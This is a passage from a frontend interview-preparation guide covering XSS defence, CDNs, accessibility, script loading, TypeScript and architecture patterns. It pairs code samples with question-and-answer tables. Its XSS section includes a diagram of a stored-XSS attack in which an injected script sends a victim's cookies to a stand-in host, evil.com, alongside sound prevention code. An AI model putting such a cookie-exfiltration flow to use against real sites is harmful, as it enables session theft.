// .eslintrc.js
module.exports = {
  extends: [
    'eslint:recommended',
    'plugin:@typescript-eslint/recommended',
    'plugin:react-hooks/recommended',
    'plugin:jsx-a11y/recommended',
    'prettier',
  ],
  rules: {
    'no-console': 'error',
    '@typescript-eslint/no-explicit-any': 'error',
    '@typescript-eslint/no-unused-vars': ['error', { argsIgnorePattern: '^_' }],
  },
};

// vitest.config.ts — coverage thresholds
import { defineConfig } from 'vitest/config';

export default defineConfig({
  test: {
    coverage: {
      provider: 'v8',
      thresholds: {
        branches: 80,
        functions: 80,
        lines: 80,
      },
    },
  },
});
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the difference between ESLint and Prettier? | Prettier formats code (whitespace, quotes). ESLint catches bugs and enforces patterns. Use together: Prettier for formatting, ESLint for logic. |
| What are Core Web Vitals? | LCP (Largest Contentful Paint) < 2.5s, INP (Interaction to Next Paint) < 200ms, CLS (Cumulative Layout Shift) < 0.1. |
| How do you prevent dependency vulnerabilities? | `npm audit`, Snyk, or GitHub Dependabot flag vulnerable packages. Add to CI to block merges on high-severity issues. |
| What is `husky` + `lint-staged`? | Husky runs Git hooks (pre-commit). `lint-staged` runs linting only on staged files — fast pre-commit quality gate. |
| What is axe-core? | An accessibility testing engine that checks rendered DOM against WCAG rules. Used via `jest-axe` or Playwright's accessibility assertions. |

---

## 14. XSS Attacks & Prevention

### Overview
Cross-Site Scripting (XSS) allows attackers to inject malicious JavaScript into trusted web pages, stealing cookies, session tokens, or performing actions as the victim. XSS is the #1 frontend security vulnerability. Defense is layered: React's default encoding, input sanitization, and Content Security Policy headers.

### XSS Attack Flow

```mermaid
sequenceDiagram
    participant A as Attacker
    participant DB as Database
    participant U as Victim Browser
    participant S as Attacker Server

    A->>DB: Store malicious script in comment field
    Note over DB: script fetches cookie to evil.com
    U->>DB: Request page with stored content
    DB-->>U: Returns HTML with injected script
    U->>U: Browser executes attacker script
    U->>S: Cookies and tokens sent to attacker
```

### Prevention Strategies

```typescript
// React's default — automatically HTML-encodes output (safe)
function CommentSafe({ comment }: { comment: string }) {
  return <div>{comment}</div>; // <script> becomes &lt;script&gt;
}

// DOMPurify — only when you MUST render HTML (rich text editors)
import DOMPurify from 'dompurify';

function RichTextDisplay({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: [],
  });
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}

// Content Security Policy — Next.js middleware
import { NextResponse } from 'next/server';

export function middleware() {
  const response = NextResponse.next();
  response.headers.set(
    'Content-Security-Policy',
    "default-src 'self'; script-src 'self'; object-src 'none';"
  );
  return response;
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What are the three types of XSS? | Stored (persisted in DB), Reflected (in URL parameter), DOM-based (client-side JS manipulation). |
| How does React protect against XSS by default? | React escapes all JSX expressions before rendering. `{userInput}` is always text — never treated as HTML. |
| When is `dangerouslySetInnerHTML` justified? | Only for rendering trusted rich text (CMS content, markdown-to-HTML). Always sanitize with DOMPurify first. |
| What is Content Security Policy? | An HTTP header telling browsers which script sources are trusted. A strict CSP blocks inline scripts and unknown origins. |
| What is stored XSS? | Attacker submits malicious content (comment, profile bio) stored in DB and rendered for all subsequent users. |

---

## 15. Content Delivery Networks

### Overview
A CDN is a geographically distributed network that caches static assets (JS, CSS, images, fonts) at edge locations near users, reducing latency and origin server load. CDNs also provide DDoS protection and TLS termination.

### CDN Request Flow

```mermaid
sequenceDiagram
    participant U as User in Sydney
    participant E as CDN Edge Sydney
    participant O as Origin Server US-East

    U->>E: GET /bundle.js
    alt Cache HIT
        E-->>U: Return cached bundle.js in ~5ms
    else Cache MISS
        E->>O: Forward request to origin
        O-->>E: Return bundle.js
        E->>E: Cache bundle.js with TTL
        E-->>U: Return bundle.js ~200ms
    end
```

### Configuration

```typescript
// next.config.ts — cache headers per route type
const nextConfig = {
  async headers() {
    return [
      {
        source: '/_next/static/:path*',
        headers: [{
          key: 'Cache-Control',
          value: 'public, max-age=31536000, immutable', // 1 year — hash in filename
        }],
      },
      {
        source: '/api/:path*',
        headers: [{
          key: 'Cache-Control',
          value: 'no-store', // never cache API responses at CDN
        }],
      },
    ];
  },
};

// CDN cache purge on deploy (Cloudflare)
async function purgeCache(urls: string[]) {
  await fetch('https://api.cloudflare.com/client/v4/zones/{zone}/purge_cache', {
    method: 'POST',
    headers: { Authorization: `Bearer ${process.env.CF_TOKEN}` },
    body: JSON.stringify({ files: urls }),
  });
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is a CDN edge node? | A server in a CDN's global network that caches content. Users are routed to the nearest edge node via Anycast DNS for lowest latency. |
| What are `Cache-Control` directives? | `max-age`: seconds to cache. `immutable`: content never changes (cache forever). `no-store`: never cache. `stale-while-revalidate`: serve stale while refreshing. |
| How do you handle CDN cache invalidation on deploy? | Content-hashed filenames (Webpack/Vite do this automatically). New hash = new URL — old files expire naturally. |
| What is CDN cache stampede? | When a cached resource expires and thousands of requests hit the origin simultaneously. Mitigated by staggered TTLs and CDN request coalescing. |
| What is the difference between a CDN and a reverse proxy? | A CDN is geographically distributed at the edge. A reverse proxy sits in front of your origin at a single location. |

---

## 16. Critical CSS

### Overview
Critical CSS is the minimal set of CSS rules needed to render above-the-fold content. Inlining it in `<head>` eliminates a render-blocking network round-trip, improving First Contentful Paint by 200–500ms on slow connections.

### Rendering Path Diagram

```mermaid
flowchart TD
    HTML["HTML received by browser"] --> PARSE["Parse HTML"]
    PARSE --> LINK["Encounter link rel=stylesheet"]
    LINK -->|"Without Critical CSS"| BLOCK["Render blocked\nuntil CSS downloads"]
    BLOCK --> RENDER["Page renders — delayed"]

    PARSE2["Parse HTML with Critical CSS inlined"] --> INLINE["Read inline style in head"]
    INLINE --> FOLD["Render above-the-fold immediately"]
    FOLD --> ASYNC["Load remaining CSS asynchronously"]
    ASYNC --> FULL["Full page styled"]

    classDef bad fill:#ef4444,color:#fff
    classDef good fill:#22c55e,color:#fff
    classDef neutral fill:#1e40af,color:#fff
    class BLOCK bad
    class FOLD,FULL good
    class HTML,PARSE,LINK,RENDER,PARSE2,INLINE,ASYNC neutral
```

### Implementation

```html
<!-- Manually defer non-critical CSS — doesn't block render -->
<link
  rel="stylesheet"
  href="/non-critical.css"
  media="print"
  onload="this.media='all'"
/>

<!-- Preload critical font -->
<link rel="preload" href="/fonts/inter.woff2" as="font" type="font/woff2" crossorigin />
```

```typescript
// vite-plugin-critical — extract and inline critical CSS at build time
import { defineConfig } from 'vite';
import criticalPlugin from 'vite-plugin-critical';

export default defineConfig({
  plugins: [
    criticalPlugin({
      criticalUrl: 'http://localhost:3000',
      criticalBase: './dist',
      criticalPages: [{ uri: '/', template: 'index' }],
      criticalConfig: { inline: true, width: 1300, height: 900 },
    }),
  ],
});
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is "above the fold"? | Content visible to the user without scrolling on initial page load. Varies by device and viewport size. |
| How is Critical CSS extracted? | A headless browser renders the page and records which CSS rules affect visible elements. Next.js does this automatically per route. |
| What metric does Critical CSS improve? | First Contentful Paint (FCP) and Largest Contentful Paint (LCP) by eliminating render-blocking stylesheets. |
| What is `rel="preload"` for CSS? | Downloads CSS at high priority without blocking rendering. Still needs an `onload` handler to apply the stylesheet. |
| Does Next.js handle Critical CSS automatically? | Yes — Next.js inlines critical CSS for each route in production builds without manual configuration. |

---

## 17. Accessibility: ARIA & Semantic HTML

### Overview
Web accessibility ensures applications are usable by people with disabilities — visual, auditory, motor, or cognitive. Semantic HTML provides meaning to assistive technologies natively; ARIA fills gaps where semantic elements don't exist or design constraints prevent their use.

### Accessibility Decision Tree

```mermaid
flowchart TD
    PREF["Always prefer\nSemantic HTML\nbutton, nav, main, header"]
    PREF -->|"Design constraint prevents\nsemantic tag"| ARIA["Add ARIA attributes\nrole, aria-label, aria-hidden"]
    ARIA --> AT["Screen Readers\nNVDA, JAWS, VoiceOver"]
    PREF --> AT

    subgraph Other["Additional Requirements"]
        KB["Keyboard Navigation\nTab, Enter, Escape, Arrow keys"]
        FC["Focus Management\nvisible focus ring"]
        CM["Color Contrast\nWCAG AA: 4.5:1 ratio"]
        SZ["Responsive Text\nrem not px"]
    end

    classDef good fill:#22c55e,color:#fff
    classDef aria fill:#8b5cf6,color:#fff
    class PREF good
    class ARIA aria
```

### Implementation

```typescript
// Semantic HTML first
function Navigation() {
  return (
    <nav aria-label="Main navigation">
      <ul>
        <li><a href="/products">Products</a></li>
        <li><a href="/about">About</a></li>
      </ul>
    </nav>
  );
}

// ARIA for custom interactive components
function CustomDropdown({ label, options }: DropdownProps) {
  const [isOpen, setIsOpen] = React.useState(false);

  return (
    <div role="combobox" aria-expanded={isOpen} aria-haspopup="listbox" aria-label={label}>
      <button onClick={() => setIsOpen(!isOpen)}>
        {label}
        <span aria-hidden="true">▼</span>
      </button>
      {isOpen && (
        <ul role="listbox">
          {options.map(opt => (
            <li key={opt.value} role="option" aria-selected={false}>
              {opt.label}
            </li>
          ))}
        </ul>
      )}
    </div>
  );
}

// Focus trap for modals
function Modal({ isOpen, onClose, children }: ModalProps) {
  const modalRef = React.useRef<HTMLDivElement>(null);

  React.useEffect(() => {
    if (isOpen) modalRef.current?.focus();
  }, [isOpen]);

  return isOpen ? (
    <div
      ref={modalRef}
      role="dialog"
      aria-modal="true"
      aria-labelledby="modal-title"
      tabIndex={-1}
      onKeyDown={e => e.key === 'Escape' && onClose()}
    >
      {children}
    </div>
  ) : null;
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is ARIA? | Accessible Rich Internet Applications — HTML attributes adding semantic meaning to non-semantic elements for screen readers. |
| What is ARIA rule #1? | Don't use ARIA unless you must. Always prefer native semantic HTML (`<button>` over `<div role="button">`). |
| What is `aria-hidden`? | Hides an element from screen readers. Use for decorative icons, duplicate text, or loading spinners. |
| What is a focus trap? | Keeping keyboard focus inside a modal while it's open. Users pressing Tab cycle only within the modal. Required for WCAG compliance. |
| What WCAG level do most enterprises target? | WCAG 2.1 AA — covers most disability categories and is required by law (ADA, EN 301 549, UK Equality Act). |

---

## 18. Script Loading: defer vs async

### Overview
By default `<script>` tags block HTML parsing while downloading and executing JavaScript. The `defer` and `async` attributes allow parallel downloading, improving page load performance. Choosing between them depends on whether the script depends on the DOM or other scripts.

### Execution Timeline Diagram

```mermaid
sequenceDiagram
    participant P as HTML Parser
    participant N as Network
    participant E as JS Engine

    Note over P,E: Normal script — blocks everything
    P->>N: Download script
    P->>P: HTML parsing paused
    N-->>E: Execute immediately
    P->>P: Resume parsing after execution

    Note over P,E: async — download parallel, execute when ready
    P->>N: Download async script in parallel
    P->>P: Parse HTML concurrently
    N-->>E: Execute as soon as downloaded — may interrupt parsing

    Note over P,E: defer — download parallel, execute after DOM ready
    P->>N: Download defer script in parallel
    P->>P: Parse HTML concurrently
    P->>P: DOM fully parsed
    N-->>E: Execute in order before DOMContentLoaded
```

### Usage Guide

```html
<!-- defer — for scripts needing the DOM, in specific order -->
<script defer src="/bundle.js"></script>
<script defer src="/analytics.js"></script>  <!-- runs after bundle.js -->

<!-- async — for independent scripts (analytics, ads) -->
<script async src="https://www.googletagmanager.com/gtag/js"></script>

<!-- Module scripts are deferred by default -->
<script type="module" src="/main.js"></script>

<!-- Preload critical scripts — download early, execute normally -->
<link rel="preload" as="script" href="/critical-bundle.js" />
<script src="/critical-bundle.js"></script>
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the difference between `defer` and `async`? | `defer`: executes after DOM is fully parsed, maintains order. `async`: executes as soon as downloaded, order not guaranteed. |
| When would you use `async`? | Independent scripts not relying on other scripts or the DOM — analytics, ads, social widgets. |
| When would you use `defer`? | App bundles, scripts needing the DOM, scripts with order dependencies. |
| What is the default for `<script type="module">`? | Deferred by default — acts like `defer`. Also enables strict mode and ES module `import`/`export`. |
| What is `rel="preload"` for scripts? | Tells the browser to download the script at high priority during HTML parsing, without blocking or executing it yet. |

---

## 19. ES6 Imports: Static vs Dynamic

### Overview
ES6 introduced two import patterns: static (resolved at build time) and dynamic (resolved at runtime). Static imports enable Tree Shaking and TypeScript type checking; dynamic imports enable code splitting and lazy loading.

### Comparison Diagram

```mermaid
flowchart TD
    subgraph Static["Static Import"]
        SI["import curly fn from module"] -->|"Build time"| TS["TypeScript type-checked\nTree-shakeable\nBundled eagerly"]
    end

    subgraph Dynamic["Dynamic Import"]
        DI["import('./module') — function call"] -->|"Runtime"| DYN["Returns Promise of Module\nCode split automatically\nLoaded on demand"]
    end

    TS --> BUNDLE["Main Bundle\nall static imports"]
    DYN --> CHUNK["Separate Chunk\nloaded when called"]

    classDef static fill:#1e40af,color:#fff
    classDef dynamic fill:#8b5cf6,color:#fff
    classDef out fill:#22c55e,color:#fff
    class SI,TS static
    class DI,DYN dynamic
    class BUNDLE,CHUNK out
```

### Implementation

```typescript
// Static import — build time, tree-shakeable
import { formatDate } from 'date-fns';
import type { Product } from './types'; // type-only — erased at build, zero bundle impact

// Dynamic import — runtime, code split
async function exportToPDF() {
  const { jsPDF } = await import('jspdf'); // ~500KB loaded only on demand
  const doc = new jsPDF();
  doc.text('Report', 10, 10);
  doc.save('report.pdf');
}

// Dynamic import with React.lazy
const ChartView = React.lazy(() =>
  import('./ChartView').then(m => ({ default: m.ChartView }))
);

// Conditional dynamic import
async function loadPlugin(name: string) {
  if (process.env.FEATURE_ENABLED) {
    const { plugin } = await import(`./plugins/${name}`);
    return plugin;
  }
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| Why not use dynamic imports for everything? | Static imports are analyzed at build time for Tree Shaking and TypeScript type checking. Dynamic imports can't be statically analyzed. |
| What does dynamic import return? | A `Promise<Module>` — the module's namespace object with all its exports. |
| What is the bundle impact of dynamic import? | Webpack/Vite automatically creates a separate chunk for each dynamic import, loaded only when the `import()` call executes. |
| Can you use dynamic import in a conditional? | Yes — `if (condition) { const m = await import('./heavy'); }` — key use case for on-demand feature loading. |
| What is `import type`? | Imports only TypeScript types — completely erased at build time. Zero runtime cost, zero bundle impact. |

---

## 20. Core Web Vitals: CLS

### Overview
Cumulative Layout Shift (CLS) measures unexpected visual instability as a page loads — content jumping around as images, ads, or fonts load. A poor CLS score degrades UX (accidental clicks) and hurts Google search ranking. Target: CLS < 0.1.

### CLS Causes & Fixes Diagram

```mermaid
flowchart TD
    subgraph Causes["Common CLS Causes"]
        C1["Images without\nwidth and height"]
        C2["Ads or embeds\nwithout reserved space"]
        C3["Web fonts causing\nFOUT or FOIT"]
        C4["Dynamic content injected\nabove existing content"]
    end

    subgraph Fixes["Fixes"]
        F1["Always set width + height\non img elements"]
        F2["Reserve space with\nmin-height placeholders"]
        F3["font-display: optional\nor preload critical fonts"]
        F4["Append new content\nat bottom, not top"]
    end

    C1 --> F1
    C2 --> F2
    C3 --> F3
    C4 --> F4

    classDef cause fill:#ef4444,color:#fff
    classDef fix fill:#22c55e,color:#fff
    class C1,C2,C3,C4 cause
    class F1,F2,F3,F4 fix
```

### Implementation

```html
<!-- Always set dimensions to prevent CLS -->
<img src="/hero.webp" width="1200" height="600" alt="Hero" loading="lazy" />

<!-- Aspect ratio box for responsive images -->
<style>
.image-container {
  aspect-ratio: 16 / 9; /* reserves space before image loads */
  overflow: hidden;
}
</style>

<!-- Preload and font-display for web fonts -->
<link rel="preload" href="/fonts/inter.woff2" as="font" type="font/woff2" crossorigin />
<style>
@font-face {
  font-family: 'Inter';
  src: url('/fonts/inter.woff2') format('woff2');
  font-display: swap;
}
</style>
```

```typescript
// Measure CLS with web-vitals library
import { onCLS } from 'web-vitals';

onCLS((metric) => {
  if (metric.value > 0.1) {
    analytics.track('poor_cls', { value: metric.value, url: location.href });
  }
});
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is CLS and how is it calculated? | CLS is the sum of unexpected layout shift scores during page load. Each shift score = impact fraction × distance fraction. Target < 0.1. |
| What is FOUT? | Flash of Unstyled Text — web font loads after fallback font is displayed, causing text to reflow and shift. Fixed with `font-display: swap` or `optional`. |
| What are the three Core Web Vitals? | LCP (Largest Contentful Paint) < 2.5s, INP (Interaction to Next Paint) < 200ms, CLS (Cumulative Layout Shift) < 0.1. |
| How does `aspect-ratio` CSS help CLS? | Reserves the correct height for an image before it loads, preventing the page from reflowing when the image arrives. |
| What is `font-display: optional`? | Browser only uses the web font if it loads within ~100ms. Otherwise fallback is used permanently — zero FOUT but web font may not show on slow connections. |

---

## 21. Essential vs Derived State

### Overview
State management clarity starts with understanding what must be stored vs what can be computed. Essential state changes independently from user interactions or external data. Derived state is always a pure function of essential state — computing it live avoids synchronization bugs and reduces state surface area.

### State Classification Diagram

```mermaid
flowchart TD
    subgraph Essential["Essential State — store in useState or store"]
        E1["Cart items\nuser adds and removes"]
        E2["User search query\nuser types"]
        E3["Filter selections\nuser clicks"]
        E4["Fetched product data\nfrom API"]
    end

    subgraph Derived["Derived State — compute with useMemo"]
        D1["Cart total\nsum of item prices"]
        D2["Item count\nlength of cart array"]
        D3["Filtered products\nfilter by query and products"]
        D4["Is cart empty\ncartItems.length === 0"]
    end

    E1 --> D1 & D2 & D4
    E2 & E4 --> D3

    classDef essential fill:#1e40af,color:#fff
    classDef derived fill:#22c55e,color:#fff
    class E1,E2,E3,E4 essential
    class D1,D2,D3,D4 derived
```

### Implementation

```typescript
// Anti-pattern: storing derived state (causes sync bugs)
function CartBad() {
  const [items, setItems] = React.useState<CartItem[]>([]);
  const [total, setTotal] = React.useState(0); // derived — can get out of sync

  const addItem = (item: CartItem) => {
    setItems(prev => [...prev, item]);
    setTotal(prev => prev + item.price); // must be manually kept in sync
  };
}

// Correct: derive from essential state
function CartGood() {
  const [items, setItems] = React.useState<CartItem[]>([]);

  // Always correct — recomputed from source of truth
  const total = React.useMemo(
    () => items.reduce((sum, item) => sum + item.price * item.quantity, 0),
    [items]
  );
  const isEmpty = items.length === 0;

  const [query, setQuery] = React.useState('');
  const { data: products = [] } = useQuery({
    queryKey: ['products'],
    queryFn: fetchProducts,
  });

  const filteredProducts = React.useMemo(
    () => products.filter(p => p.name.toLowerCase().includes(query.toLowerCase())),
    [products, query]
  );
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is essential state? | State that changes independently — from user interactions or data fetching. Cannot be computed from other state. |
| What is derived state? | State that is always a pure function of other state. Should be computed, not stored, to avoid synchronization bugs. |
| When should you store derived state? | When computing it is prohibitively expensive and `useMemo` is too complex — very rare in practice. |
| What is the risk of storing derived state? | Synchronization bugs — the derived value gets out of sync with its sources, producing inconsistent UI. |
| How does this apply to Redux/Zustand? | Use selectors (`createSelector` from Reselect) to compute derived state from the store — never duplicate it as a separate slice. |

---

## 22. TypeScript Advanced Concepts

### Overview
Senior TypeScript interviews test understanding of generics (type safety without `any`), structural typing, access modifiers, decorators for cross-cutting concerns, and the practical distinction between `type` and `interface`.

### Type System Map

```mermaid
flowchart TD
    subgraph Gen["Generics"]
        G1["Type-flexible without any\nfunction identity T val T T"]
    end
    subgraph AC["Access Modifiers"]
        A1["private — class-only\nprotected — class and subclass\nreadonly — immutable after init"]
    end
    subgraph TG["Type Guards"]
        TG1["Narrow union types at runtime\nfunction isUser x x is User"]
    end
    subgraph TI["type vs interface"]
        TI1["interface — mergeable, extendable\ntype — unique, unions, intersections"]
    end
    subgraph ST["Structural Typing"]
        ST1["Compatible if same shape\nduck typing at compile time"]
    end

    classDef node fill:#8b5cf6,color:#fff
    class G1,A1,TG1,TI1,ST1 node
```

### Key Patterns

```typescript
// 1. Generic function — type-flexible without 'any'
function getFirst<T>(array: T[]): T | undefined {
  return array[0];
}
const first = getFirst([1, 2, 3]); // inferred: number | undefined

// 2. as const — deep immutability at compile time
const config = {
  endpoints: { auth: '/api/auth', products: '/api/products' },
  retries: 3,
} as const;
// config.retries = 4; — TS error: readonly

// 3. Type Guard — narrow union types
type Admin = { role: 'admin'; permissions: string[] };
type User = { role: 'user'; email: string };
type Principal = Admin | User;

function isAdmin(p: Principal): p is Admin {
  return p.role === 'admin';
}

function greet(p: Principal) {
  if (isAdmin(p)) {
    console.log('Permissions:', p.permissions); // TS narrows to Admin here
  }
}

// 4. Decorator — cross-cutting logic on methods
function log(target: object, key: string, descriptor: PropertyDescriptor) {
  const original = descriptor.value;
  descriptor.value = function (...args: unknown[]) {
    console.log(`Calling ${key}`, args);
    const result = original.apply(this, args);
    console.log(`${key} returned`, result);
    return result;
  };
  return descriptor;
}

class ProductService {
  @log
  getProduct(id: string) { return { id, name: 'Widget' }; }
}

// 5. type vs interface — practical distinction
interface UserShape { id: string; name: string; }
interface UserShape { email: string; } // declaration merging — only for interface

type UserId = string;                          // primitive alias — not possible with interface
type ProductOrService = Product | Service;     // union — not possible with interface
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is structural typing in TypeScript? | Two types are compatible if they have the same property shape, regardless of declared name. `{ id: string }` is assignable to `{ id: string }` even if they're different named types. |
| When would you use `type` vs `interface`? | `interface` for object shapes that might be extended or merged (component props, API responses). `type` for unions, intersections, mapped types, and primitive aliases. |
| What is a type guard? | A function returning `arg is Type` — narrows a union to a specific member within a conditional block so TS knows the exact type. |
| What does `as const` do? | Makes every property a literal type (`'admin'` not `string`) and marks all properties `readonly`. Prevents widening. |
| What is the `private` access modifier? | Restricts access to the declaring class only. TypeScript `private` is compile-time only; use `#` for true JS private fields at runtime. |

---

## 23. Backend for Frontend Pattern

### Overview
The BFF (Backend for Frontend) pattern introduces a dedicated server layer between client applications and backend microservices. Instead of one general-purpose API serving all clients, each client type (web, mobile, IoT) gets its own BFF tailored to its specific data shape and performance needs.

### Architecture Diagram

```mermaid
flowchart TD
    subgraph Clients["Client Applications"]
        WEB["Web App\nReact"]
        MOB["Mobile App\niOS and Android"]
        TV["TV App\nSmart TV"]
    end

    subgraph BFFs["BFF Layer"]
        WBFF["Web BFF\nfull data, desktop layout"]
        MBFF["Mobile BFF\nminimal data, battery-efficient"]
        TBFF["TV BFF\nsimplified UI, large images"]
    end

    subgraph Backend["Core Microservices"]
        AUTH["Auth Service"]
        PROD["Product Service"]
        ORDER["Order Service"]
        SEARCH["Search Service"]
    end

    WEB --> WBFF
    MOB --> MBFF
    TV --> TBFF

    WBFF --> AUTH & PROD & ORDER & SEARCH
    MBFF --> AUTH & PROD & ORDER
    TBFF --> PROD & SEARCH

    classDef client fill:#22c55e,color:#fff
    classDef bff fill:#8b5cf6,color:#fff
    classDef backend fill:#1e40af,color:#fff
    class WEB,MOB,TV client
    class WBFF,MBFF,TBFF bff
    class AUTH,PROD,ORDER,SEARCH backend
```

### Implementation

```typescript
// Web BFF — aggregates multiple services, shapes for desktop
import { Hono } from 'hono';

const app = new Hono();

app.get('/product/:id', async (c) => {
  const { id } = c.req.param();

  // Aggregate from multiple services in parallel
  const [product, reviews, recommendations] = await Promise.all([
    productService.get(id),
    reviewService.getFor(id, { limit: 10 }),
    recommendationService.getRelated(id, { limit: 8 }),
  ]);

  return c.json({
    product,
    reviews: {
      items: reviews,
      averageRating: reviews.reduce((s, r) => s + r.rating, 0) / reviews.length,
    },
    recommendations,
    seoMetadata: { // web-only concern
      title: product.name,
      description: product.description.slice(0, 160),
    },
  });
});

// Mobile BFF — minimal payload
app.get('/product/:id', async (c) => {
  const product = await productService.get(c.req.param('id'));
  return c.json({
    id: product.id,
    name: product.name,
    price: product.price,
    imageUrl: product.images[0], // mobile: only first image
  });
});
```

### Implementation Approaches

| Approach | Description | When to Use |
|---|---|---|
| Dedicated BFFs | Separate BFF per client type | Different teams own each client |
| Shared BFF | One BFF for multiple clients | Simpler setup, small team |
| GraphQL BFF | Single endpoint, clients specify fields | When flexibility matters more than simplicity |

### Interview Talking Points

| Question | Answer |
|---|---|
| What problem does BFF solve? | A single API forced to serve all clients leads to over-fetching (mobile gets too much) or under-fetching (web doesn't get enough). |
| How does Netflix use BFF? | Netflix has separate BFFs for each client type (iOS, Android, Web, TV) because each platform needs different data formats, image sizes, and feature sets. |
| What is the difference between dedicated and shared BFF? | Dedicated: maximum optimization per client, preferred when teams are separate. Shared: simpler but risks becoming a new monolith. |
| Can a BFF use GraphQL? | Yes — GraphQL is a natural fit since clients declare exactly which fields they need. The BFF resolver handles aggregation and auth. |
| What are BFF security responsibilities? | Authentication (validate tokens), authorization (filter data per role), rate limiting, and request validation — BFF is the security boundary. |

---

## 24. RADIO Framework for System Design

### Overview
RADIO is a structured framework for front-end system design interviews. It ensures comprehensive coverage of all design dimensions and demonstrates seniority by proactively addressing non-functional concerns.

### RADIO Framework Diagram

```mermaid
flowchart TD
    R["R — Requirements\nFunctional + Non-Functional\n5-10 min"]
    A["A — Architecture\nHigh-level design\nMVC or component structure\n5-10 min"]
    D["D — Data Model and API\nClient-side types\nAPI style: REST, GraphQL, WS\n10 min"]
    I["I — Interface Optimizations\nNetwork, rendering, caching\n15-20 min"]
    O["O — Observability\nAccessibility + Security\nLogging + Monitoring\n5 min"]

    R --> A --> D --> I --> O

    classDef phase fill:#8b5cf6,color:#fff
    class R,A,D,I,O phase
```

### Example: Design a Facebook-style News Feed

```typescript
// R — Requirements
// Functional: display feed, infinite scroll, like/comment, create post
// Non-functional: mobile-first, offline support, LCP < 2s, WCAG AA

// A — Architecture (MVC)
// Model: FeedStore (Zustand), UserStore
// View: FeedList, FeedItem, CreatePost
// Controller: useFeed hook

// D — Data Model
interface FeedItem {
  id: string;
  author: Pick<User, 'id' | 'name' | 'avatarUrl'>;
  content: string;
  mediaUrls: string[];
  likeCount: number;
  commentCount: number;
  createdAt: string;
  viewerHasLiked: boolean;
}

// API: GraphQL with cursor pagination
const FEED_QUERY = gql`
  query Feed($after: String, $first: Int!) {
    feed(after: $after, first: $first) {
      edges {
        node {
          id author { id name avatarUrl }
          content likeCount commentCount createdAt viewerHasLiked
        }
      }
      pageInfo { hasNextPage endCursor }
    }
  }
`;

// I — Optimizations
// - TanStack Virtual: render only visible items (virtualization)
// - Optimistic updates for likes (immediate UI feedback)
// - Service Worker for offline feed cache
// - Image lazy loading with IntersectionObserver

// O — Observability
// - Sentry for error tracking
// - web-vitals for LCP/CLS/INP monitoring
// - aria-label on all interactive elements
// - CSRF protection on mutations
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What does RADIO stand for? | Requirements, Architecture, Data Model, Interface (Optimizations), Observability. |
| How much time on Requirements? | 5-10 minutes. Clarify 3-4 functional and 3-4 non-functional requirements. Don't over-specify. |
| What architecture pattern does RADIO recommend? | MVC for clear separation — Model: data stores, View: React components, Controller: hooks orchestrating queries/mutations. |
| What API style for a social feed? | GraphQL — eliminates over-fetching (mobile vs desktop differ), supports subscriptions, cursor pagination is natural. |
| What non-functional requirements do seniors proactively raise? | Accessibility (WCAG), offline support (Service Worker), i18n, performance budgets (LCP < 2.5s), error monitoring. |

---

## 25. Front-end Architecture Patterns

### Overview
Frontend architecture patterns define how responsibilities are separated within the client codebase. From foundational MVC to modern Clean Architecture, each pattern solves a specific scaling problem. Choosing the right pattern depends on team size, application complexity, and testability requirements.

### Pattern Evolution Diagram

```mermaid
flowchart LR
    MVC["MVC\n1979\nFoundational"] -->|"Fat controller"| MVP["MVP\nPassive view\nBetter testability"]
    MVC -->|"Scale to teams"| HMVC["HMVC\nMultiple MVC units"]
    MVP -->|"Fat presenter"| MVVM["MVVM\nTwo-way binding\nVue.js"]
    MVVM -->|"Add navigation"| MVVMC["MVVM-C\nCoordinator layer"]
    MVVMC -->|"Mobile strictness"| VIPER["VIPER\nSingle responsibility\neach layer"]
    MVC -->|"Framework independence"| CLEAN["Clean Architecture\nInner/outer layers"]
    CLEAN -->|"Distributed teams"| HEX["Hexagonal\nPorts and Adapters"]

    classDef old fill:#f59e0b,color:#fff
    classDef mid fill:#8b5cf6,color:#fff
    classDef modern fill:#22c55e,color:#fff
    class MVC old
    class MVP,MVVM,HMVC mid
    class MVVMC,VIPER,CLEAN,HEX modern
```

### Pattern Implementations

```typescript
// MVC — Web interpretation
// Model (Zustand store)
const useProductStore = create<ProductStore>((set) => ({
  products: [],
  setProducts: (products) => set({ products }),
}));

// Controller (hook)
function useProductController() {
  const { setProducts } = useProductStore();
  const loadProducts = async () => {
    const data = await fetchProducts();
    setProducts(data);
  };
  return { loadProducts };
}

// View (React component — no business logic)
function ProductList() {
  const products = useProductStore(s => s.products);
  const { loadProducts } = useProductController();
  React.useEffect(() => { loadProducts(); }, []);
  return <ul>{products.map(p => <li key={p.id}>{p.name}</li>)}</ul>;
}

// Clean Architecture — dependency rule enforced
// Entity — pure data, zero framework dependency
interface Product { id: string; name: string; price: number; }

// Use Case — application business logic
class GetProductUseCase {
  constructor(private readonly repo: ProductRepository) {}
  async execute(id: string): Promise<Product> {
    const product = await this.repo.findById(id);
    if (!product) throw new Error('Product not found');
    return product;
  }
}

// Interface Adapter — React layer (outermost, depends inward)
function useProduct(id: string) {
  const useCase = new GetProductUseCase(new HttpProductRepository());
  return useQuery({ queryKey: ['product', id], queryFn: () => useCase.execute(id) });
}
```

### VIPER Structure

```
Router
  |
View → Presenter <→ Interactor <→ Entity
```

- **View** — passive UI layer, delegates everything to Presenter
- **Presenter** — prepares data for View, sends requests to Interactor
- **Interactor** — business logic, fetches data from Entity
- **Entity** — data model layer, contains only data (no business logic)
- **Router** — handles navigation between screens

### Architecture Pattern Comparison

| Pattern | Solves | Problem Remains | Best For |
|---|---|---|---|
| MVC | Separation of concerns | Fat controller, view logic | Small-medium apps |
| HMVC | MVC scalability | Complexity, inconsistency | Large multi-team apps |
| MVP | View as pure UI | Fat presenter | Testable, logic-heavy UIs |
| MVVM | Complex UI binding | Learning curve | Two-way data binding apps |
| MVVM-C | Navigation logic | More files/interfaces | Mobile-style navigation |
